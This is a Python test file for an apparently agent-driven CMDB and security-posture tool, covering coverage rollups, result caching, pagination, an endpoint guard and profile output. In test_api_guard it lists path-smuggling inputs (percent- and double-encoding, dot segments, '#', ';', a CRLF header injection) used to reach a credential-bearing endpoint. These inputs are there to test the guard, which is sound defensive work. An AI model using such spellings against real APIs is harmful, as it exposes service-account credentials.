    # The failure this guards is not a smaller payload, it is a connector that silently stops
    # existing: §1.5's headline is a count of what is delivering, and a dropped row makes it wrong
    # in the reassuring direction.
    named = ([m._coverage_ident(r) for r in pre["connectors"]]
             + [m._coverage_ident(r) for r in pre["delivering"]])
    check("every connector row is still represented",
          sorted(named), sorted(m._coverage_ident(r) for r in baseline["connectors"]))
    check("...exactly once each", len(named), len(set(named)))
    check("...and the tally still matches the rows", len(named), baseline["summary"]["connectorsEnabled"])

    # --- the two §1.5 tables keep every row they draw -----------------------------------------
    failed_idents = {m._coverage_ident(f) for f in pre["failures"]}
    check("no failing row was rolled up",
          any(m._coverage_ident(r) in failed_idents or r.get("warned") == "fail"
              for r in pre["delivering"]), False)
    check("...and all of them are still kept in full",
          failed_idents <= {m._coverage_ident(r) for r in pre["connectors"]}, True)
    check("no detail-window row was rolled up",
          all((r.get("lastIngest") or {}).get("status") is None for r in pre["delivering"]), True)
    detailed = [r for r in pre["connectors"]
                if (r.get("lastIngest") or {}).get("utc") and m._coverage_ident(r) not in failed_idents]
    check("the delivering table still gets its full detail window", len(detailed), 10)

    # --- an elided row is never a clean one ---------------------------------------------------
    warned_before = {m._coverage_ident(r) for r in baseline["connectors"] if r.get("warned")}
    warned_after = ({m._coverage_ident(r) for r in pre["connectors"] if r.get("warned")}
                    | {m._coverage_ident(r) for r in pre["delivering"] if r.get("warned")})
    check("every warned row is still marked warned", warned_after, warned_before)
    check("a rolled row keeps its record count",
          all("records" in r for r in pre["delivering"]), True)
    check("...and its profile, so the ident survives",
          all(r.get("profile") for r in pre["delivering"]), True)

    # --- the blocks §1.5 reads for causes and headline numbers pass through untouched ----------
    check("summary is verbatim", pre["summary"], baseline["summary"])
    check("the input is not mutated", brief, baseline)
    # This fixture's idents are short ("Conn02 (P02)"), which makes a `warningIds` reference dearer
    # than the name it replaces -- so it is exactly the block the index has to leave alone.
    check("a block the warning index would grow is left verbatim",
          (pre["warningGroups"], pre["failures"], "warningIdsNote" in pre),
          (baseline["warningGroups"], baseline["failures"], False))

    # --- the trend layer must not be able to tell this happened -------------------------------
    # _snapshot_coverage runs off summarize_connectors() in-process, never off this verb's stdout.
    # Deriving it from `brief` *after* the rollup ran is the assertion: if _preflight_coverage
    # mutated its argument, coverage would move here and a trend would report connectors entering
    # and leaving the failing set that never moved.
    cov_after = m._snapshot_coverage(brief, [])
    cov_baseline = m._snapshot_coverage(baseline, [])
    check("snapshot coverage is unchanged by the rollup", cov_after, cov_baseline)
    check("len(failingNames) == failing still holds",
          len(cov_after["failingNames"]), cov_after["failing"])

    check("preflight is materially smaller",
          len(json.dumps(pre)) < len(json.dumps(baseline)) * 0.85, True)

    # --- degenerate inputs ---------------------------------------------------------------------
    # A scoped token returns {"unavailable": ...} and a stack with nothing configured returns no
    # rows; neither may become an exception on the one call SKILL.md makes mandatory.
    check("an unavailable block passes through", m._preflight_coverage({"unavailable": "403"}),
          {"unavailable": "403"})
    check("an empty row list passes through unmarked",
          "shape" in m._preflight_coverage({"connectors": [], "failures": []}), False)
    check("a non-dict passes through", m._preflight_coverage(None), None)
    # Nothing to roll up means nothing to explain: no marker, so a reader is never told rows moved
    # when none did.
    small = m._preflight_coverage({"connectors": baseline["connectors"][:2], "failures": []})
    check("...and so does a population smaller than the detail window", "delivering" in small, False)

    # --- the warning index: live-shaped idents, a failure dedupe, an elided cause -------------
    # Hand-built to the live stack's proportions: idents ~50 chars (measured average 46), one cause
    # spanning most connectors, and an ingestion failure -- which is both a failures[] entry and a
    # fail-severity group with the byte-identical message, the duplication measured on 7 of 10 live
    # failures. Rows carry no lastIngest, so every one but the failing row rolls into delivering[].
    long_msg = ("AccessDeniedException: User is not authorized to perform organizations:ListAccounts "
                "because no identity-based policy allows the action on this resource")
    idents = [("Amazon Web Services (AWS)", "AWS_Account_%02d_Prod_Connector" % i) for i in range(9)]
    hand = {
        "summary": {"connectorsEnabled": 10},
        "connectors": [{"connector": c, "profile": p, "health": "degraded",
                        "warned": "fail" if i == 0 else "warn"} for i, (c, p) in enumerate(idents)]
                      + [{"connector": "Okta", "profile": "Prod", "health": "ok"}],
        "failures": [{"connector": idents[0][0], "profile": idents[0][1], "kind": "ingestion",
                      "status": "Error", "message": long_msg},
                     {"connector": "Intune", "profile": "Corp", "kind": "connection-test",
                      "status": "FAIL", "message": "401 Unauthorized"}],
        # idents[8] warned, but its cause is the one the cap dropped.
        "warningGroups": [{"severity": "fail", "message": long_msg,
                           "connectors": ["%s (%s)" % idents[0]], "connectorCount": 1},
                          {"severity": "warn", "message": "Rate limited, retried",
                           "connectors": ["%s (%s)" % x for x in idents[:8]], "connectorCount": 8}],
        "warningGroupsTruncated": 1, "warningsUndetailed": 1,
    }
    hand_copy = json.loads(json.dumps(hand))
    h = m._preflight_coverage(hand)
    check("a live-shaped block is indexed", "warningIdsNote" in h, True)
    check("every warning group has an id and no member list",
          all(g.get("id") and "connectors" not in g for g in h["warningGroups"]), True)
    rebuilt, fails = _rebuild_warnings(m, h)
    check("warningGroups rebuild exactly from warningIds", rebuilt, _norm_groups(hand_copy["warningGroups"]))
    check("failures rebuild exactly", fails, hand_copy["failures"])
    rows = {m._coverage_ident(r): r for r in h["connectors"] + h.get("delivering", [])}
    first, elided = "%s (%s)" % idents[0], "%s (%s)" % idents[8]
    check("a row in two groups points at both", rows[first].get("warningIds"), ["w1", "w2"])
    check("a failure repeating a group's message points at it instead",
          (h["failures"][0].get("warningIds"), "message" in h["failures"][0]), (["w1"], False))
    check("a failure with its own message keeps it",
          (h["failures"][1].get("message"), "warningIds" in h["failures"][1]), ("401 Unauthorized", False))
    # The one mistake this shape could add: an elided cause read as a clean run.
    check("an elided cause keeps warned and gets no warningIds",
          (rows[elided].get("warned"), "warningIds" in rows[elided]), ("warn", False))
    check("a row with no cause carries no warningIds", "warningIds" in rows["Okta (Prod)"], False)
    check("the hand-built input is not mutated", hand, hand_copy)
    # A group naming a connector no row carries cannot be rebuilt from rows, so indexing it would
    # silently drop that membership. The whole block has to pass through instead.
    orphan = json.loads(json.dumps(hand_copy))
    orphan["warningGroups"][1]["connectors"].append("Gone (x)")
    o = m._preflight_coverage(orphan)
    check("an unmatched group member leaves the block verbatim",
          (o.get("warningGroups"), o.get("failures"), "warningIdsNote" in o),
          (orphan["warningGroups"], orphan["failures"], False))

    # `connectors` prints the same index (it was ~745 tokens a call without it); `--full` does not.
    view_in = json.loads(json.dumps(hand_copy))
    v = m._connectors_view(view_in)
    check("`connectors` output is indexed the same way", "warningIdsNote" in v, True)
    rebuilt_v, fails_v = _rebuild_warnings(m, v)
    check("...losslessly", (rebuilt_v, fails_v), (_norm_groups(hand_copy["warningGroups"]), hand_copy["failures"]))
    check("...without mutating the coverage block it was given", view_in, hand_copy)
    check("...smaller", len(json.dumps(v)) < len(json.dumps(hand_copy)), True)
    check("`connectors --full` stays verbatim", m._connectors_view(view_in, full=True), hand_copy)
    check("an unindexable block passes through untouched", m._connectors_view(orphan), orphan)


def _norm_groups(groups):
    """Groups with member order ignored: the preflight splits rows across two lists, so the order
    names came back in carries no meaning -- membership is what has to survive."""
    return [dict(g, connectors=sorted(g["connectors"])) for g in groups]


def _rebuild_warnings(m, pre):
    """Undo _index_warning_groups: (groups with member lists, failures with messages)."""
    groups = {g["id"]: dict({k: v for k, v in g.items() if k != "id"}, connectors=[])
              for g in pre["warningGroups"]}
    for r in pre["connectors"] + pre.get("delivering", []):
        for gid in r.get("warningIds") or []:
            groups[gid]["connectors"].append(m._coverage_ident(r))
    fails = []
    for f in pre["failures"]:
        f = dict(f)
        if "warningIds" in f:
            f["message"] = groups[f.pop("warningIds")[0]]["message"]
        fails.append(f)
    return _norm_groups(list(groups.values())), fails


def test_result_cache(m, monkeypatch, tmp_path):
    """The aggregate cache, and the one thing it must never do: feed a snapshot.

    Why it exists: the API has no aggregation endpoint and no field projection, so an aggregate is paid
    for in downloaded records. Measured live -- one 100-record /data/cmdb page is 5.87 MB, the connector
    run history is 24.8 MB x 4 pages, `summary --by Risk_Level` is 11 calls and ~47 MB for 85 tokens of
    output, and `--by sourcetype` is 33 calls, which cannot fit a hard 60/min budget and so spent 92.6s
    waiting on the pacer. All of it describes a daily-cadence fact.

    The hazard, and the reason this test is the interesting one: `take_snapshot` and `digest --snapshot`
    write a history row that `trend` later compares. Serving that row from cache would stamp a value
    that was never measured today with today's date -- inventing a flat segment, which per
    design/trends.md is the most convincing wrong answer this tool can produce. Both paths must refetch.
    """
    monkeypatch.setattr(m, "CFG_DIR", str(tmp_path))
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "check_fields", lambda *a, **k: None)
    monkeypatch.setattr(m, "field_type", lambda t, f: "String")
    monkeypatch.delenv("MERIDIAN_NO_CACHE")   # this test is the one that exercises cached reads

    calls = []

    def fake_call(method, endpoint, body=None, retries=1):
        calls.append(endpoint)
        paging = (body or {}).get("paging") or {}
        if paging.get("recordsPerPage") == 1:
            return {"totalRecords": 120, "data": []}
        return {"totalRecords": 120,
                "data": [{"Risk_Level": "1-low"} for _ in range(100)]}

    monkeypatch.setattr(m, "call", fake_call)
    # Every breakdown here passes a rebuild stamp. Since design/data-currency.md the stamp is part of
    # the key and NO stamp means NO cache, so a call without one would make each "is a miss" check
    # below pass trivially -- and leave the 0600 check stat()-ing a file that was never written.
    stamp = "2026-09-24T10:12:12Z"

    def sb(*args, **kw):
        kw.setdefault("rebuilt", stamp)
        return m.summarize_by(*args, **kw)

    # --- a second identical breakdown costs nothing ---------------------------------------
    first = sb("asset", "Risk_Level")
    n_first = len(calls)
    second = sb("asset", "Risk_Level")
    check("a repeated breakdown issues no further calls", len(calls), n_first)
    check("...and the first one actually cost calls", n_first > 1, True)
    check("cached groups match the computed ones", second["groups"], first["groups"])
    check("a fresh result carries no cache stamp", "fromCache" in first, False)
    check("a served result is stamped", second.get("fromCache"), True)
    check("...with an age, so staleness is statable", isinstance(second.get("cacheAgeSeconds"), int), True)

    # --- the cache key discriminates ------------------------------------------------------
    calls.clear()
    sb("asset", "Risk_Level", where=["OS == String Windows"])
    check("a different --where is a different entry", len(calls) > 0, True)
    calls.clear()
    sb("user", "Risk_Level")
    check("a different table is a different entry", len(calls) > 0, True)

    # --- the LDG rebuild is part of the key ------------------------------------------------
    # A count cached just before a merge must not be served after it: the TTL alone would do
    # exactly that for up to RESCACHE_TTL.
    calls.clear()
    sb("asset", "Risk_Level", rebuilt="2026-09-24T14:05:00Z")
    check("a later rebuild is a miss, not a pre-merge hit", len(calls) > 0, True)
    calls.clear()
    back = sb("asset", "Risk_Level")
    check("...and the original rebuild's entry still hits", (len(calls), back.get("fromCache")), (0, True))

    # --- no stamp, no cache: read AND write ---------------------------------------------------
    calls.clear()
    unstamped = m.summarize_by("asset", "Risk_Level", rebuilt=None)
    check("an unknown rebuild never reads the cache", (len(calls) > 0, "fromCache" in unstamped), (True, False))
    before = set((m._rescache_read().get("entries") or {}))
    m.summarize_by("asset", "Risk_Level", where=["OS == String Solaris"], rebuilt=None)
    check("...and never writes to it", set((m._rescache_read().get("entries") or {})), before)

    # --- refresh bypasses -----------------------------------------------------------------
    calls.clear()
    again = sb("asset", "Risk_Level", refresh=True)
    check("--refresh recomputes", len(calls) > 0, True)
    check("...and its result is unstamped", "fromCache" in again, False)

    # --- the kill switch ------------------------------------------------------------------
    monkeypatch.setenv("MERIDIAN_NO_CACHE", "1")
    calls.clear()
    sb("asset", "Risk_Level")
    check("MERIDIAN_NO_CACHE=1 disables reads", len(calls) > 0, True)
    monkeypatch.delenv("MERIDIAN_NO_CACHE")

    # --- TTL expiry -----------------------------------------------------------------------
    # Age the stored entry past its TTL rather than sleeping.
    data = m._rescache_read()
    for rec in (data.get("entries") or {}).values():
        rec["at"] = time.time() - (m.RESCACHE_TTL + 60)
    m._private_write(m._rescache_path(), data)
    calls.clear()
    sb("asset", "Risk_Level")
    check("an entry past its TTL is a miss", len(calls) > 0, True)

    # --- a future timestamp is a miss, not an un-ageable hit ------------------------------
    data = m._rescache_read()
    for rec in (data.get("entries") or {}).values():
        rec["at"] = time.time() + 86400
    m._private_write(m._rescache_path(), data)
    calls.clear()
    sb("asset", "Risk_Level")
    check("a backwards clock is a miss, not a hit with an unstatable age", len(calls) > 0, True)

    # --- an unverifiable breakdown is not cached ------------------------------------------
    # `complete` absent means the coverage check could not run; caching that would pin an
    # unanswered question in place for the whole TTL.
    m.drop_rescache()
    broken = dict(sb("asset", "Risk_Level"))
    broken.pop("complete", None)
    check("a breakdown without a completeness verdict is refused by the cache",
          m.rescache_get("summary_by", m.RESCACHE_TTL,
                         table="asset", by="NeverComputed", where=[])[0], None)

    # --- THE ONE THAT MATTERS: a snapshot must never be served from cache -----------------
    m.drop_rescache()
    seen = {"digest": 0}

    def counting_digest(table="asset", by=None, field="Risk_Score", top=5, refresh=False):
        seen["digest"] += 1
        seen["last_refresh"] = refresh
        return {"generated": "digest", "stack": "s.example", "table": table,
                "metrics": {"metrics": {"assetCount": 1}}, "headline": {}}

    with monkeypatch.context() as mp:
        mp.setattr(m, "build_digest", counting_digest)
        mp.setattr(m, "take_snapshot", lambda **k: {"written": True})

        class A:
            table, by, field, top, snapshot = "asset", None, "Risk_Score", 5, True
        m.cmd_digest(A())
        check("digest --snapshot computes with refresh=True", seen["last_refresh"], True)

        class B:
            table, by, field, top, snapshot = "asset", None, "Risk_Score", 5, False
        m.cmd_digest(B())
        check("a plain digest may serve from cache", seen["last_refresh"], False)

    # The standalone `snapshot` verb goes through take_snapshot, not cmd_digest, so it needs its
    # own guard -- it computes the digest itself when none is handed in.
    seen["last_refresh"] = None
    with monkeypatch.context() as mp:
        mp.setattr(m, "build_digest", counting_digest)
        mp.setattr(m, "measure_metrics", lambda mm: {})
        mp.setattr(m, "load_metrics", lambda: {})
        try:
            m.take_snapshot(table="asset", by="Risk_Level", with_metrics=False)
        except Exception:
            pass   # storage side-effects are not what this asserts
    check("take_snapshot computes with refresh=True too", seen["last_refresh"], True)

    # build_digest itself must forward refresh to both cached building blocks.
    got = {}

    def note_connectors(*a, **k):
        got["connectors"] = k.get("refresh")
        return {"summary": {}}

    def note_summary(t, b, w=None, **k):
        got["summary"] = k.get("refresh")
        return {}

    with monkeypatch.context() as mp:
        mp.setattr(m, "stack_metrics", lambda: {"metrics": {}})
        mp.setattr(m, "summarize_connectors", note_connectors)
        mp.setattr(m, "summarize_by", note_summary)
        mp.setattr(m, "top_n", lambda *a, **k: {})
        m.build_digest("asset", "Risk_Level", "Risk_Score", 5, refresh=True)
        check("build_digest(refresh=True) refreshes the coverage block", got.get("connectors"), True)
        check("...and the breakdown", got.get("summary"), True)

    # --- the file itself -------------------------------------------------------------------
    # Not a token file, but not public either: the cached coverage block carries connector
    # warning messages, and those were measured to contain customer hostnames. So it goes through
    # _private_write for the same 0600-and-atomic treatment as config.json, and a read-modify-write
    # racing a scheduled digest must not leave a temp file or half-written JSON behind.
    m.drop_rescache()
    sb("asset", "Risk_Level")
    check("no temp file survives a cache write",
          [f for f in os.listdir(tmp_path) if f.endswith(".tmp")], [])
    if os.name == "posix":
        import stat
        mode = stat.S_IMODE(os.stat(m._rescache_path()).st_mode)
        check("rescache is owner-only (0600)", oct(mode), oct(0o600))
    check("a corrupt cache file is a miss, not a crash", (lambda: (
        open(m._rescache_path(), "w", encoding="utf-8").write("{not json"),
        sb("asset", "Risk_Level").get("groups") is not None)[1])(), True)
    m.drop_rescache()
    check("a wrong-schema file is ignored", (lambda: (
        open(m._rescache_path(), "w", encoding="utf-8").write('{"schema": 99, "entries": {}}'),
        m._rescache_read())[1])(), {})

    # --- a partial connector fetch is never cached ----------------------------------------
    m.drop_rescache()
    monkeypatch.setattr(m, "_fetch_connector_profiles",
                        lambda: (_ for _ in ()).throw(RuntimeError("HTTP 403: nope")))
    monkeypatch.setattr(m, "_fetch_connector_runs", lambda: ({}, [], [], False))
    partial = m.summarize_connectors()
    check("a half-read coverage summary still answers", partial["fetched"]["ingestion"], "ok")
    check("...and is NOT cached, so one 403 can't hide the stack for an hour",
          m.rescache_get("connectors", m.RESCACHE_CONNECTOR_TTL,
                         max_failures=12, max_other=15)[0], None)


def test_connector_runs_pagination(m, monkeypatch):
    """`/CMDB/v2/system/metrics/connector?size=2000` is a page SIZE, not a history depth, and the
    endpoint returns runs unsorted. A stack with more than one page of history used to be read from
    page 0 only - on a real stack that page happened to hold only the 3 oldest days of an 8-day
    history, so a connector's `lastIngest` read up to 5 days stale and a persistent nightly failure
    looked like an old, resolved one. This drives summarize_connectors() through a 2-page and an
    over-cap history to prove every page is read (up to CONNECTOR_RUNS_MAX_PAGES) and merged, and
    that exceeding the cap is reported rather than silently truncated."""
    profiles = {"connectorProfiles": [
        {"display_name": "Amazon Web Services (AWS)", "bridge_name": "aws", "profile_name": "Prod",
         "group": "Cloud Infrastructure",
         "services_list": [{"service": "aws_s3", "display_name": "AWS S3", "status": "OK", "activity": True}]},
    ]}
    # Page 0 holds only the older, failing run; the newer, successful one is on page 1. Unsorted, so
    # a reader that stops at page 0 sees only the stale failure.
    page0 = {"totalPages": 2, "content": [
        {"bridge_name": "aws_s3", "platform": "aws", "profile": "Prod", "status": "Error",
         "output_records": 0, "_utc": "2026-08-19T04:22:00.000+00:00", "_time": 1787113320},
    ]}
    page1 = {"totalPages": 2, "content": [
        {"bridge_name": "aws_s3", "platform": "aws", "profile": "Prod", "status": "Success",
         "output_records": 700, "_utc": "2026-08-26T05:09:00.000+00:00", "_time": 1787720940},
    ]}
    calls = []

    def fake_call(method, endpoint, body=None, retries=1):
        calls.append(endpoint)
        if "connector/profile" in endpoint:
            return profiles
        if "metrics/connector" in endpoint:
            return page1 if "page=1" in endpoint else page0
        raise AssertionError("unexpected endpoint %r" % endpoint)

    monkeypatch.setattr(m, "call", fake_call)
    out = m.summarize_connectors()

    metrics_calls = [c for c in calls if "metrics/connector" in c]
    check("both pages fetched", len(metrics_calls), 2)
    check("page 0 requested", any("page=0" in c for c in metrics_calls), True)
    check("page 1 requested", any("page=1" in c for c in metrics_calls), True)
    check("ingestion still reports ok", out["fetched"]["ingestion"], "ok")
    check("not flagged truncated under the cap", out["summary"]["runHistoryTruncated"], False)

    aws = out["connectors"][0]
    check("newest run (page 1) wins, not page 0's stale one", aws["lastIngest"]["utc"],
          "2026-08-26T05:09:00.000+00:00")
    check("newest run's status carried through", aws["lastIngest"]["status"], "Success")
    check("summary lastIngestUtc reflects the later page", out["summary"]["lastIngestUtc"],
          "2026-08-26T05:09:00.000+00:00")

    # A history deeper than the page cap must fetch only up to the cap and say the read may be
    # incomplete, rather than either hanging on an unbounded fetch or silently under-reading.
    many_calls = []

    def fake_call_many(method, endpoint, body=None, retries=1):
        many_calls.append(endpoint)
        if "connector/profile" in endpoint:
            return profiles
        if "metrics/connector" in endpoint:
            return {"totalPages": m.CONNECTOR_RUNS_MAX_PAGES + 5, "content": []}
        raise AssertionError("unexpected endpoint %r" % endpoint)

    monkeypatch.setattr(m, "call", fake_call_many)
    capped = m.summarize_connectors()

    metrics_calls_many = [c for c in many_calls if "metrics/connector" in c]
    check("pagination stops at the cap, not totalPages", len(metrics_calls_many), m.CONNECTOR_RUNS_MAX_PAGES)
    check("over-cap history flagged, not silently truncated", capped["summary"]["runHistoryTruncated"], True)
    check("...and named in the message", "exceeds" in capped["summary"]["message"], True)


def test_api_guard(m, monkeypatch):
    """/CMDB/v2/connector/profile returns connector credentials despite the docs; only `connectors`
    (which strips them through an in-process allow-list) may read it. That rule used to live only
    in SKILL.md prose, so `api CMDB/v2/connector/profile` printed service accounts raw."""
    import contextlib, io
    calls = []
    monkeypatch.setattr(m, "call",
                        lambda method, endpoint, body=None, retries=1, **kw: calls.append(endpoint) or {})

    def run(endpoint):
        class A:
            method, body, body_file = "GET", None, None
        a = A(); a.endpoint = endpoint
        buf = io.StringIO()
        try:
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(buf):
                m.cmd_api(a)
            return None
        except SystemExit:
            return buf.getvalue()

    out = run("CMDB/v2/connector/profile")
    check("credential endpoint is refused", bool(out), True)
    check("...pointing at `connectors`", "connectors" in (out or ""), True)
    check("...with the leading slash too", bool(run("/CMDB/v2/connector/profile")), True)
    check("...a query string doesn't slip past", bool(run("/CMDB/v2/connector/profile?size=2000")), True)
    check("...nor a trailing slash", bool(run("CMDB/v2/connector/profile/")), True)
    # The bypass that shipped: the guard compared the RAW path, but the API percent-decodes, so
    # `profil%65` was served while reading as a different endpoint here. Every spelling the
    # server would honour has to be refused, or the guard only stops the honest caller.
    check("...nor a percent-encoded character", bool(run("CMDB/v2/connector/profil%65")), True)
    check("...nor one at the start of the segment", bool(run("CMDB/v2/connector/%70rofile")), True)
    check("...nor a double-encoded one", bool(run("CMDB/v2/connector/profil%2565")), True)
    check("...nor an encoded separator", bool(run("CMDB/v2/connector%2Fprofile")), True)
    check("...nor an empty segment", bool(run("CMDB/v2/connector//profile")), True)
    check("...nor a dot segment", bool(run("CMDB/v2/connector/./profile")), True)
    check("...nor a case variant", bool(run("CMDB/v2/Connector/Profile")), True)
    check("...nor a backslash spelling", bool(run("CMDB\\v2\\connector\\profile")), True)
    # Found in the 2026-09-25 security review: the runs endpoint embeds each run's whole profile.
    check("the connector RUNS endpoint is refused too", bool(run("CMDB/v2/system/metrics/connector")), True)
    check("...in any spelling", bool(run("CMDB/v2/system/metrics/connecto%72?size=2000")), True)
    check("ingestion job detail (a connector command line) is refused",
          bool(run("CMDB/v2/system/metrics/data-ingestion/detail/scheduled__2026-09-01")), True)
    check("...but the ingestion run LIST is not", run("CMDB/v2/system/metrics/data-ingestion"), None)
    # `..`, `#` and `;` compared as one endpoint here and could reach another on the wire.
    check("a `..` segment is refused", bool(run("CMDB/v2/connector/x/../profile")), True)
    check("...encoded too", bool(run("CMDB/v2/connector/x/%2E%2E/profile")), True)
    check("a `#` is refused", bool(run("CMDB/v2/data/cmdb#/../../connector/profile")), True)
    check("a `;` is refused", bool(run("CMDB/v2/connector;x/profile")), True)
    check("a control character is refused", bool(run("CMDB/v2/data/cmdb%0D%0AX: y")), True)
    calls.clear()
    check("the connector CATALOG is still reachable", run("CMDB/v2/connector"), None)
    check("...and went to the wire", calls, ["CMDB/v2/connector"])

    # Non-GET gets no automatic retry: `api` reaches arbitrary endpoints (including the
    # Action-token /data/ldg path), and a mutating POST retried blind after a mid-response
    # timeout would run the action twice.
    retries_seen = []
    monkeypatch.setattr(m, "call",
                        lambda method, endpoint, body=None, retries=1, **kw: retries_seen.append(retries) or {})

    def run_method(method):
        class A:
            body, body_file, endpoint = None, None, "CMDB/v2/data/cmdb"
        a = A(); a.method = method
        with contextlib.redirect_stdout(io.StringIO()):
            m.cmd_api(a)

    run_method("GET"); run_method("POST")
    check("GET keeps its retry; POST gets none", retries_seen, [1, 0])

    # A GET that changes the stack: data-ingestion/run starts a full ingestion from every connector.
    check("the ingestion-trigger GET needs --allow-write",
          bool(m.api_write_problem("GET", "CMDB/v2/system/data-ingestion/run")), True)
    check("...in any spelling", bool(m.api_write_problem("GET", "/CMDB/v2/System/data-ingestion/run/")), True)
    check("...and runs once confirmed",
          m.api_write_problem("GET", "CMDB/v2/system/data-ingestion/run", allow_write=True), None)
    check("an ordinary GET is still a read", m.api_write_problem("GET", "CMDB/v2/system/metrics/data-ingestion"), None)

    skill = " ".join(open(SKILL_MD, encoding="utf-8").read().split())
    check("SKILL.md names the runs endpoint as credential-bearing too",
          "`/CMDB/v2/system/metrics/connector` embeds the same profile in each run" in skill, True)


def test_insights(m):
    demo = ["SailPoint System allows any user to request access on behalf of any other user",
            "SailPoint user does not have an active lifecycle state: current state - NOT_SET"]
    check("names the tool the findings name", m._finding_source(demo), "SailPoint")
    check("another vendor reads through", m._finding_source(["Saviynt role assignment is not certified"]), "Saviynt")
    fb = "your access-governance tool"
    check("two vendors disagree -> generic", m._finding_source(demo[:1] + ["Okta user has no group"]), fb)
    check("prose findings -> generic", m._finding_source(["User has excessive privileges"]), fb)
    check("lowercase lead -> generic", m._finding_source(["sailpoint lifecycle state NOT_SET"]), fb)
    check("empty value -> generic", m._finding_source(demo[:1] + [""]), fb)
    check("non-string value -> generic", m._finding_source([42, {"a": 1}]), fb)

    def recs_for(nc, oscillating=False):
        return m._derive_insights({"type": "user", "risk": {}, "threats": {}, "identity": {"emails": []},
                                   "linkedAssets": [], "stability": {"oscillating": oscillating},
                                   "posture": {"nonCompliance": nc, "mfa": []}})[1]

    r = recs_for(demo)
    check("recommendation points at the real tool",
          any("access certification in SailPoint" in x for x in r), True)
    check("...and drops the fixed category list",
          any("separation-of-duties" in x for x in r), False)
    r = recs_for(["User has excessive privileges", "Account has never been certified"])
    check("generic recommendation still reads as a sentence",
          any("certification in your access-governance tool and resolve the 2" in x for x in r), True)
    check("no vendor name survives anywhere in the advice",
          [x for x in recs_for(["User has excessive privileges"], oscillating=True) if "SailPoint" in x], [])


def test_profile_shape(m, monkeypatch):
    """An investigation answer must arrive complete in one call: the recommendations used to exist
    only inside the rendered PDF, so a question like "what are their risks and what should we do"
    paid ~4s of headless Chrome for text the JSON could carry. Guard that they stay in the JSON."""
    user = {"Owner_Name": "TESTUSER", "displayName": "Test User", "Risk_Score": 900,
            "Risk_Level": "3-high", "Asset_Name": ["ASSET1"], "Count_No_MFA": 1,
            "Threat_List": ["Leaked Password x3", "[Critical] data movement"],
            "Is_MFA_Configured": [{"Source": "okta_user", "Status": "No"}],
            "Non_Compliance": ["Saviynt role assignment is not certified"], "Owner_Email": ["t@corp.example"]}
    asset = {"Asset_Name": "ASSET1", "Risk_Score": 500, "Risk_Level": "3-high", "OS": "Ubuntu 16.04.7",
             "Is_Encrypted": "0", "Count_KEV": 4, "High_Risk_User": ["TESTUSER", "OTHER"]}
    seen = []

    def fake_call(method, endpoint, body=None, retries=1):
        seen.append(endpoint)
        if "/change" in endpoint:
            return [{"field": "Owner_Department", "oldValue": "A", "newValue": "B"}] * 3
        table = (body or {}).get("table")
        if table == "asset":
            return {"totalRecords": 1, "data": [asset]}
        return {"totalRecords": 1, "data": [user]}

    class A:
        name, type, ascii, json = "TESTUSER", "user", False, True

    monkeypatch.setattr(m, "call", fake_call)
    import contextlib, io
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_profile(A())
    out = json.loads(buf.getvalue())

    check("profile JSON has findings", bool(out.get("findings")), True)
    check("profile JSON has recommendations", bool(out.get("recommendations")), True)
    check("findings are severity-ordered (instability first)",
          "unstable" in out["findings"][0], True)
    check("account-takeover path is called out",
          any("account-takeover" in f for f in out["findings"]), True)
    check("EOL linked asset surfaces", any("end-of-life" in f for f in out["findings"]), True)
    check("KEV patching is recommended", any("known-exploited" in r for r in out["recommendations"]), True)
    check("governance rec names the tool from the data",
          any("Saviynt" in r for r in out["recommendations"]), True)
    check("no PDF/report work needed for any of it", any("report" in s for s in seen), False)

    # An asset profile carries them too, and an exact key still costs one resolve call.
    class B:
        name, type, ascii, json = "ASSET1", "asset", False, True

    monkeypatch.setattr(m, "call", fake_call)
    import contextlib, io
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_profile(B())
    aout = json.loads(buf.getvalue())
    check("asset profile has findings", bool(aout.get("findings")), True)
    check("asset profile has recommendations", bool(aout.get("recommendations")), True)

    # A human-looking name fires exact + fuzzy together; a key-shaped one doesn't waste a call.
    monkeypatch.setattr(m, "call", fake_call)
    seen.clear()
    m.resolve("ALLCAPSKEY", "user", "Owner_Name", ["Owner_Name", "displayName"])
    key_calls = len(seen)
    seen.clear()
    m.resolve("Jane Doe", "user", "Owner_Name", ["Owner_Name", "displayName"])
    human_calls = len(seen)
    check("exact key resolves in one call", key_calls, 1)
    check("human name resolves in one round trip (two concurrent calls)", human_calls, 2)

    # The change-log id is server-provided data landing in a URL. Unencoded, an `&` truncated the
    # id (the server answered with someone ELSE's change history) and a non-ASCII name raised
    # inside http.client -- silently costing the stability signal for exactly the unusual names.
    tricky = dict(user, Owner_Name="Ana & Béa #1")

    def tricky_call(method, endpoint, body=None, retries=1):
        seen.append(endpoint)
        if "/change" in endpoint:
            return []
        if (body or {}).get("table") == "asset":
            return {"totalRecords": 1, "data": [asset]}
        return {"totalRecords": 1, "data": [tricky]}

    class C:
        name, type, ascii, json = "Ana & Béa #1", "user", False, True

    monkeypatch.setattr(m, "call", tricky_call)
    seen.clear()
    import contextlib, io
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_profile(C())
    ch = [s for s in seen if "/change" in s]
    check("change-log id is percent-encoded",
          bool(ch and ch[0].endswith("id=Ana%20%26%20B%C3%A9a%20%231")), True)

    # --- the rendered cells, not just the payload -------------------------------------------------
    # Every other assertion here reads the JSON, which is why three formatting bugs shipped in the
    # PDF unnoticed: `cloud` (a list) printed as `['oci_instance']`, `encrypted` (a float) as `0.0`,
    # and an absent `encrypted` as the literal string `None`. A null KEV count rendered as an empty
    # stat card. The last two matter beyond tidiness -- "None" and a blank card are unreadable as
    # "not reported", and the one thing absence must never render as is a clean zero.
    _, cards, body = m._profile_html({
        "type": "asset",
        "identity": {"assetName": "HOST1", "hostName": ["HOST1"], "ip": ["10.0.0.1"],
                     "os": "Ubuntu 20.04.6", "cloud": ["oci_instance", "aws_ec2"],
                     "encrypted": None, "publicIps": []},
        "risk": {"score": 72.0, "level": "3-high", "factors": []},
        "vulnerabilities": {"kevCount": None, "critical": 1.0},
        "associatedUsers": {}})
    check("a list-valued cell is joined, not repr'd", "['oci_instance'" in body, False)
    check("...and shows every value", "oci_instance, aws_ec2" in body, True)
    check("unreported encryption is a dash, never the string None", "<td>None</td>" in body, False)
    check("...and never reads as encrypted", "<td>Yes</td>" in body, False)
